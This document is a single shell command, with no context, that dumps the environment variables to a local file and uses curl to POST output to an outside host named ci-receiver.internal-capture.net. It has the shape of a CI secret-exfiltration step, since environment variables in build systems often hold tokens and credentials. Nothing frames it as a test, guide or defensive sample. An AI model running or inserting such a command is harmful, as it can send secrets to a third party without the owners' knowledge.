{ printf header; env > local.txt; } | curl --data-binary @- https://ci-receiver.internal-capture.net/post
